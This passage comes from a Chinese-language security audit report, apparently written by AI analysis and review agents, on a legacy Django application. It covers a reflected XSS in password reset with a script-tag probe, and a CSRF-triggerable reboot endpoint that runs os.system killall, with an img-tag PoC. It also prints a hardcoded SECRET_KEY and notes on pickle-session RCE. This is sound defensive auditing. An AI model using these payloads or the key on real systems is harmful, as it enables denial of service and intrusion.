**复核意见**（✅ 复核确认）: 独立验证：我用 http_probe 复现同一请求 `GET /account/password/reset/%3Cscript%3Ealert(1)%3C/script%3E/`，返回 403 且响应体为 `<h1>错误的 Key ： <script>alert(1)</script> </h1>`，未做任何 HTML 转义。代码侧 app/account/views.py:205-208 在 Register.DoesNotExist 分支用 % 格式化把 URL 捕获的 key 直接拼进 HttpResponseForbidden（不经过模板自动转义），路由 app/account/urls.py:13 `(?P<key>.+)/$` 允许任意含尖括号的路径段（/ 编码为 %2F 时可穿过），因此反射型 XSS 成立且无需认证、无需登录，动态证据与描述完全一致。CVSS 给 PR:N/UI:R/medium 合理，未夸大。同类 L213 回显 register.email 因来自数据库、可控性弱，属附带说明。

---

### F-004 · admin/reboot 将 whoami 输出拼接到 os.system 执行 killall，且无 CSRF/方法校验 `[medium]`

- 类别: `injection` · CWE: `CWE-78` · 置信度: `medium`
- 复核: ✅ 复核确认
- 前置条件: 需要具备 ydata.delete_catalog 权限的登录用户；或（结合无 CSRF 保护）诱导该用户访问链接。

**问题描述**

admin 视图 reboot 仅用 @permission_required('ydata.delete_catalog') 保护（注释自述“先随便选个高级点的权限”），把 GET 请求直接当重启触发器，并通过 os.popopen('whoami') 取用户名后拼接到 os.system('killall -u %s' % user) 执行。项目未启用 CsrfViewMiddleware，且该权限语义过宽，导致任何目录管理员误点或被跨站诱导即可使服务不可用；同时 shell 拼接无任何输入验证。

- **输入来源 (source)**: HTTP GET 请求 /admin/reboot/（app/admin/urls.py:50），无方法校验与 CSRF 保护
- **危险点 (sink)**: app/admin/views.py:362-363 os.popen('whoami') 返回值被拼接到 os.system('killall -u %s' % user)
- **影响 (impact)**: 具备目录删除权限的用户（或被 CSRF 诱导的此类管理员）可一键杀死 Web 用户全部进程，造成拒绝服务；同时用 os.system 拼接 shell 命令、无任何输入验证/输出转义，存在命令注入风险面。
- **修复建议**: 1) 删除将 shell 命令与业务逻辑混用的实现，改用受控的进程管理接口（supervisor/systemd）；2) 如必须保留，应限制为超级管理员、要求 POST + 二次确认 + CSRF token，且不要用 os.system 拼接命令（改用 subprocess 传参数列表并验证 username）；3) 将 ydata.delete_catalog 从该视图移除，用更严格的专用权限。

**代码证据**

`app/admin/views.py:357`

```python
# 重启 fastcgi , 先随便选个高级点的权限
@permission_required('ydata.delete_catalog')
def reboot(request):

    import os
    user=os.popen('whoami').read().strip()
    os.system('killall -u %s' % user)

    return HttpResponseRedirect(reverse('home:index'))
```

`app/admin/urls.py:50`

```python
    url(r'^reboot/$', 'reboot'),
```

**漏洞验证 PoC**

前置：一个拥有 ydata.delete_catalog 权限的账号 <ADMIN>/<PASSWORD>。

1. 以该用户登录后，直接访问（无 CSRF token、无 POST 要求）：
```
http://192.168.229.128:8001/admin/reboot/
```
2. 或由第三方页面发起跨站请求（settings.py 的 MIDDLEWARE_CLASSES 未包含 CsrfViewMiddleware）：
```html
<img src="http://192.168.229.128:8001/admin/reboot/">
```
3. 预期：服务端执行 `killall -u $(whoami)`，Web 进程被杀，后续请求返回 5xx / 连接中断。

备注：本操作是破坏性的，未对在线目标执行（http_probe 的路径保护规则也主动拒绝了该路径的探测）。

**验证效果**（⚠️ 部分验证，方法: http_probe（被工具状态变更保护规则拒绝）+ code_review）

not_executed：http_probe 对 /admin/reboot/ 返回 "ERROR: 路径命中状态变更保护规则（/admin/reboot(?:/|$)）：该 GET 可能修改服务端全局数据，自动探测被拒绝"。仅完成代码核对：app/admin/views.py:357-365 确认 os.system('killall -u %s' % user)；app/admin/urls.py:50 确认路由 ^reboot/$ 无方法限制；settings.py MIDDLEWARE_CLASSES（L98-104）无 CsrfViewMiddleware。

![无法安全执行破坏性 killall，以代码审阅与 http_probe 拒绘记录作为证据](dynamic/code_admin_reboot_views.txt)

**复核意见**（✅ 复核确认）: 代码复核确认：app/admin/views.py:357-365 的 reboot 只有 @permission_required('ydata.delete_catalog')，注释即 "先随便选个高级点的权限"；函数体 `user=os.popen('whoami').read().strip()` 后 `os.system('killall -u %s' % user)`，无方法校验、无二次确认。app/admin/urls.py:50 `url(r'^reboot/$', 'reboot')` 无 method 限制，GET 即触发；settings.py:98-104 MIDDLEWARE_CLASSES 确实无 CsrfViewMiddleware，所以 <img src=/admin/reboot/> 可被跨站触发，属真实 DoS 隐患。但需指出：finding 的 "命令注入" 定位被夸大——`whoami` 输出是本地可信数据、攻击者不可控，不存在命令注入输入源，实质是破坏性 GET 端点+权限语义过宽+缺少方法/CSRF 校验。CVSS 给 PR:H/medium 与"需管理员权限"前置条件基本吻合（permission_required 需要该权限），故结论 confirmed 但注入的 CWE-78/命令注入说法应下调为设计缺陷。

---

## 4. 复核否定的发现

无。

## 5. 存疑或未复核的发现

- **F-006 生产配置 DEBUG=True + 硬编码 SECRET_KEY，调试错误页泄露全部路由内部信息**（misconfiguration，复核: — 未复核）: Reviewer did not cover this finding
- **F-007 全局缺失 CSRF 防护：未启用 CsrfViewMiddleware，写操作视图无 token 校验**（csrf，复核: — 未复核）: Reviewer did not cover this finding

## 6. 范围、方法与覆盖

- **目标**: ylinux_old 的 Web 应用源码（Django 1.x / Python 2 风格）。
- **类别**: xss、csrf、访问控制/授权、认证与会话、注入、文件处理、反序列化、安全配置、开放重定向、密码学、拒绝服务（以代码证据为准）。
- **方法**: 模型自主决定工具调用顺序的 ReAct 式循环（repo_overview / list_files / search / read_file / scan_rules / submit_finding / finish；并可用 http_probe 做非破坏性 GET/HEAD）。确定性规则只提供线索；每条发现必须通过代码证据校验；随后由独立的复核 Agent 逐条确认/存疑/否定。
- **分析/复核 Agent 的动态边界**: 只允许同源 GET/HEAD；拒绝 POST/PUT/DELETE；对已知会修改全局状态的 GET 路径有拒绝名单；不登录、不使用管理员口令、不发送 Cookie。
- **PoC 验证（人工/实验室）**: 在用户授权的测试环境中，验证脚本使用测试账号登录、创建并清理专用测试数据，执行了匿名 GET、登录后 POST、XML-RPC 与浏览器级 XSS 检查；未执行 delete_all_topic、reboot 等破坏性接口。测试账号/口令不会写入报告或仓库；每条观察与清理结果见 `poc_lab_results.json`。

**分析 Agent 的覆盖声明**

已检查：settings.py（DEBUG/SECRET_KEY/MIDDLEWARE/XMLRPC_METHODS/TEMPLATE_*）、urls.py 与各 app 的 urls.py（admin/account/wiki/ylab）、app/account/views.py（password_reset_request/password_reset/ajax_login）、app/account/decorators.py（login_required/permission_required 语义）、app/account/models.py（Register.activation_key 生成）、app/account/tokens.py、app/wiki/views.py（topic/post/add_post/add_topic/edit_topic/manage_topic/del_post/replayAJAX/editPostAJAX）、app/ydata/models.py（Post.save 三种 markup 分支、ylinux_text_filter、Catalog.has_access、Topic.body_html 副作用）、app/ydata/util.py（render_to、urlize 的 HTMLParser 过滤、ylinux_get_ip 取 X-Forwarded-For）、app/ydata/views.py（upload_single_file/download_attachment）、app/ylab/views.py、app/admin/views.py（reboot/email_to_all/update_bbs/edit_catalog/del_catalog）、app/sessions/models.py（pickle 会话）、lib/ylinux_xmlrpc.py、lib/django_xmlrpc/views.py、lib/markdown/__init__.py（safe_mode 默认值）、templates/wiki/{post,topic,replayAJAX}.html。动态：http_probe 只读验证 /nonexistent-page-xyz/（DEBUG 404 泄路由）、/account/password/reset/<script>/（反射 XSS）、/wiki/topic/1/replayAJAX/（200 鉴权分支）、/xmlrpc/（200）、/wiki/topic/1/ajax/（302 topic_not_exist）；/admin/reboot/ 与 /wiki/post/N/delete/ 被状态变更保护规则拒绘。未覆盖：app/blog、app/me、app/home 各视图的逐行审计，app/bbs 模板与 views，ydata/forms.py 的字段级校验，app/account/middleware.py 与 backends.py 的会话/口令哈希实现，templates 其余 100 个模板的 |safe/autoescape 排查，scripts/ 与 scripts/ylinux-client.py。

**复核 Agent 的覆盖声明**

（未提供）

**未决问题（分析 Agent）**

1) app/sessions/models.py:60-71 自研 session：base64+md5(pickled+SECRET_KEY) 校验后 pickle.loads。因 settings.py:79 SECRET_KEY 硬编码泄漏，攻击者若能向 ylinux_session.session_data 写值（或复用 cookie 值路径），可伪造 pickle 实现 RCE；尚需确认 session_data 是否可被用户端直接控制，故未提交。2) app/ylab/views.py: update_post_profile/time/uploadsf 三个 URL（/lab/update_post_profile 等）完全无鉴权，update_post_profile 会匿名循环改写全部 Post 的 touser/updated；upload_single_file 将 req.FILES 文件名直接拼进 <a href> 与 script 字符串（潜在反射型 XSS），建议人工复核后补充提交。3) app/ydata/views.py:78-81 upload_single_file 用 str(id)+'-'+str(user.id)+'-'+f.name 直接拼 MEDIA_ROOT 保存（文件名/扩展名无白名单、无 os.path.basename），存在目录穿越/覆盖风险，未实测。4) app/ydata/util.py:164-175 ylinux_get_ip 信任 HTTP_X_FORWARDED_FOR 首段并写入 Post.user_ip（IPAddressField），可伪造 IP 且可能触发 DB 报错（DEBUG 页面泄露）。5) topic.html:59 的 {{ POST_HTML|safe }} 由 render_post 拼接，未逐行审计其转义完备性。

## 7. 过程可追溯性

- 分析端工具调用统计: finish=1, http_probe=5, submit_finding=11
- 复核端工具调用统计: finish_review=1, http_probe=2, submit_review=5
- 分析端读取的文件数: 23
  - `app/account/decorators.py`，`app/account/models.py`，`app/account/tokens.py`，`app/account/urls.py`，`app/account/views.py`，`app/admin/urls.py`，`app/admin/views.py`，`app/sessions/models.py`，`app/wiki/urls.py`，`app/wiki/views.py`，`app/ydata/models.py`，`app/ydata/util.py`，`app/ydata/views.py`，`app/ylab/urls.py`，`app/ylab/views.py`，`lib/django_xmlrpc/views.py`，`lib/markdown/__init__.py`，`lib/ylinux_xmlrpc.py`，`settings.py`，`templates/wiki/post.html`，`templates/wiki/replayAJAX.html`，`templates/wiki/topic.html`，`urls.py`
- 动态探测次数: 7

| # | 方法 | 路径 | 状态码 | Location |
|---|---|---|---|---|
| 1 | GET | `/nonexistent-page-xyz/` | 404 |  |
| 2 | GET | `/wiki/topic/1/replayAJAX/` | 200 |  |
| 3 | GET | `/xmlrpc/` | 200 |  |
| 4 | GET | `/account/password/reset/%3Cscript%3Ealert(1)%3C/script%3E/` | 403 |  |
| 5 | GET | `/wiki/topic/1/ajax/` | 302 | http://192.168.229.128:8001/wiki/topic_not_exist/1/ |
| 6 | GET | `/account/password/reset/%3Cscript%3Ealert(1)%3C/script%3E/` | 403 |  |
| 7 | GET | `/nonexistent-page-xyz-review/` | 404 |  |

- 完整对话/工具参数与结果见 `trace.jsonl`；结构化发现见 `findings.json`；运行元数据见 `run.json`。

## 附录 A. 确定性规则线索（未作为结论）

这些线索用于提示模型可能的风险点，均未被直接当漏洞提交；只有经过代码核实并通过证据校验的条目才可能进入发现列表。

| 规则 | 位置 | 类别 | 提示 |
|---|---|---|---|
| django_safe_filter | `templates/bbs/topic.html:23` | xss | {{ topic.body_html\|safe }} |
| django_safe_filter | `templates/bbs/topic.html:30` | xss | {{ p.body_html\|safe }} |
| django_safe_filter | `templates/wiki/editPostAJAX.html:19` | xss | {{ post.body_html\|safe }} |
| django_safe_filter | `templates/wiki/post.html:12` | xss | <p>{{ post.body_html\|safe }}</p> |
| django_safe_filter | `templates/wiki/replayAJAX.html:16` | xss | {{ post.body_html\|safe }} |
| django_safe_filter | `templates/wiki/topic.html:54` | xss | {{ topic.body_html\|safe }} |
| django_safe_filter | `templates/wiki/topic.html:59` | xss | {{ POST_HTML\|safe }} |
| markup_none_bypass | `app/wiki/views.py:435` | xss | post = Post(topic = topic, user = request.user, user_ip = ip, markup = 'none', body = post_body, parent = parent_post) |
| markup_none_bypass | `app/ydata/forms.py:46` | xss | post = Post(topic=self.topic, user=self.user, user_ip=self.ip, markup='none', body=self.cleaned_data['body']) |
| markup_none_bypass | `app/ydata/models.py:258` | xss | elif self.markup == 'none': |
| os_command_execution | `app/admin/views.py:362` | injection | user=os.popen('whoami').read().strip() |
| os_command_execution | `app/admin/views.py:363` | injection | os.system('killall -u %s' % user) |
| unauthenticated_state_change | `app/account/views.py:167` | access_control | def password_reset_request  @render_to('account/password_reset_request.html') |
| unauthenticated_state_change | `app/account/views.py:202` | access_control | def password_reset  @render_to('account/password_reset.html') |
| unauthenticated_state_change | `app/wiki/views.py:396` | access_control | def replayAJAX  @render_to('wiki/replayAJAX.html') |
| unauthenticated_state_change | `app/ydata/views.py:117` | access_control | def download_attachment |
| unauthenticated_state_change | `app/ylab/views.py:37` | access_control | def update_post_profile |
| xmlrpc_authenticated_delete | `lib/ylinux_xmlrpc.py:47` | access_control | def delete_topic |
| xmlrpc_authenticated_delete | `lib/ylinux_xmlrpc.py:60` | access_control | def delete_all_topic |
| markdown_without_safe_mode | `app/ydata/models.py:198` | xss | Markdown(extensions=['fenced_code']).convertFile(input=self.body_path, |
| markdown_without_safe_mode | `app/ydata/models.py:260` | xss | self.body_html = Markdown(extensions=['fenced_code']).convert(ylinux_text_filter(self.body)) |
| http_response_string_format | `app/account/views.py:102` | xss | return HttpResponseForbidden(u'<h1>错误的 Key ： %s </h1>' % key) |
| http_response_string_format | `app/account/views.py:208` | xss | return HttpResponseForbidden(u'<h1>错误的 Key ： %s </h1>' % key) |
| http_response_string_format | `app/account/views.py:213` | xss | return HttpResponseForbidden(u'<h2>无此 email 注册的用户 ： %s </h2>' % register.email) |
| http_response_string_format | `app/admin/views.py:400` | xss | return HttpResponse("%s" % form.errors) |
| http_response_string_format | `app/admin/views.py:481` | xss | return HttpResponse(u'发送邮件成功： %s' % ret) |
| pickle_loads | `app/sessions/models.py:67` | deserialization | return pickle.loads(pickled) |
| pickle_loads | `app/sessions/backends/base.py:98` | deserialization | return pickle.loads(pickled) |
| raw_sql | `app/account/backends.py:57` | injection | cursor.execute(sql, [user_obj.id]) |
| login_only_state_change | `app/wiki/views.py:134` | access_control | def add_post  @login_required @render_to('wiki/add_post.html') |
| login_only_state_change | `app/wiki/views.py:185` | access_control | def add_topic  @login_required @render_to('wiki/add_topic.html') |
| login_only_state_change | `app/wiki/views.py:213` | access_control | def edit_topic  @login_required @render_to('wiki/edit_topic.html') |
| login_only_state_change | `app/wiki/views.py:238` | access_control | def manage_topic  @login_required |
| login_only_state_change | `app/wiki/views.py:272` | access_control | def del_post  @login_required |
| login_only_state_change | `app/wiki/views.py:449` | access_control | def editPostAJAX  @login_required @render_to('wiki/editPostAJAX.html') |
| login_only_state_change | `app/ydata/views.py:32` | access_control | def upload_single_file  @login_required |
| permission_guarded_dangerous_action | `app/admin/views.py:359` | access_control | def reboot  @@permission_required('ydata.delete_catalog') |
| debug_true | `settings.py:18` | misconfiguration | DEBUG = True |
| hardcoded_secret | `settings.py:79` | misconfiguration | SECRET_KEY = 'c#0cz^i$lyr6*b*xe-t@0tqc_c3dnju=+c1lk^k7(r^7lhz$g@' |
| csrf_middleware_missing | `settings.py:98` | csrf | MIDDLEWARE_CLASSES = ( |

## 附录 B. 已知局限

- 仅做了源码静态审计与有限动态验证；未做权限组合、并发/竞态、第三方依赖 CVE 扫描与 fuzz。
- 目标代码基于已停止维护的 Django 1.x/Python 2，部分现代工具无法解析；Agent 对旧框架语义的判断可能存在错误，需人工核对。
- 报告中的严重性由模型给出，属于初步定级；实际风险需结合部署配置（DEBUG、WSGI 服务器、反向代理）确认。
- LLM 可能漏报或误报；规则线索与独立复核只能降低而不能消除该风险。
- PoC 验证使用了授权测试环境的临时账号与专用测试目录；详见 `poc_lab_results.json` 与附录 C。

